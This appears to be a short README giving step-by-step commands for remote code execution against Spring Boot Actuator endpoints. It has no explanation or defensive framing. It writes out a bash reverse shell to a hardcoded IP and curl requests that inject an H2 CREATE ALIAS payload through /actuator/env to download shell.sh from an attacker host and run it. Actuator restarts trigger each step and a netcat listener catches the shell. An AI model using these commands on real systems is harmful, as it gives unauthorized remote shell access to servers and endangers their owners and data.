# Springboot-Actuator-RCE

## Create a shell.sh on the attacker server and host it python

    #!/bin/bash
    bash -i >& /dev/tcp/10.9.201.135/9999 0>&1

    python -m http.server 80

## Get shell.sh from attacker server

    curl -X 'POST' -H 'Content-Type: application/json' -H 'x-9ad42dea0356cb04: 172.16.0.21' --data-binary $'{\"name\":\"spring.datasource.hikari.connection-test-query\",\"value\":\"CREATE ALIAS EXEC AS CONCAT(\'String shellexec(String cmd) throws java.io.IOException { java.util.Scanner s = new\',\' java.util.Scanner(Runtime.getRun\',\'time().exec(cmd).getInputStream()); if (s.hasNext()) {return s.next();} throw new IllegalArgumentException(); }\');CALL EXEC(\'wget http://attacker-ip/shell.sh -O /tmp/shell.sh\');\"}' "https://victim-server/actuator/env" -k


## Restart actuator to get the shell.sh file from attacker

    curl -X POST https://victim-server/actuator/restart/

## Execute the shell

    curl -X 'POST' -H 'Content-Type: application/json' -H 'x-9ad42dea0356cb04: 172.16.0.21' --data-binary $'{\"name\":\"spring.datasource.hikari.connection-test-query\",\"value\":\"CREATE ALIAS EXEC AS CONCAT(\'String shellexec(String cmd) throws java.io.IOException { java.util.Scanner s = new\',\' java.util.Scanner(Runtime.getRun\',\'time().exec(cmd).getInputStream()); if (s.hasNext()) {return s.next();} throw new IllegalArgumentException(); }\');CALL EXEC(\'bash /tmp/shell.sh\');\"}' "https://victim-server/actuator/env" -k


## Start a netcat listener on the attacher machine

    nc -lvp <port-in-the-shell.sh>

## Restart actuator to execute the shell
    
    curl -X POST https://victim-server/actuator/restart/


